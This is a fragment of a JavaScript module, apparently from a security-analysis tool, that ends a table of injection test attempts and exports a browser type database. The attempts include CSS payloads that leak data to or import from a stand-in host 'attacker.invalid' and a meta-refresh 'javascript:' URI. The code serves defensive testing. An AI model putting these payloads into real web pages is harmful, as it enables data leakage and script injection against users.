        { name: 'css-url-exfil', trigger: 'contains', payload: 'body{background:url(https://attacker.invalid/leak)}' },
        { name: 'css-import',    trigger: 'contains', payload: '@import url(https://attacker.invalid/x.css);' },
      ],
    },
    // `<meta http-equiv="refresh" content="...">` redirect / script URI.
    'meta-refresh': {
      attempts: [
        { name: 'meta-refresh-url', trigger: 'contains', payload: '0;url=javascript:alert(1)' },
      ],
    },
  },
};

// Compose the deep-frozen browser TypeDB from shared ES Core + shared Web
// globals + browser DOM/Web APIs. `extendTypeDB` automatically syncs
// `Document.createElement*` from `tagMap` and `Element.setAttribute*` from
// `attrSinks`, then deep-freezes the result.
const DEFAULT_TYPE_DB = extendTypeDB(extendTypeDB(ES_CORE_TYPEDB, SHARED_WEB_TYPEDB), BROWSER_PATCH);

module.exports = DEFAULT_TYPE_DB;
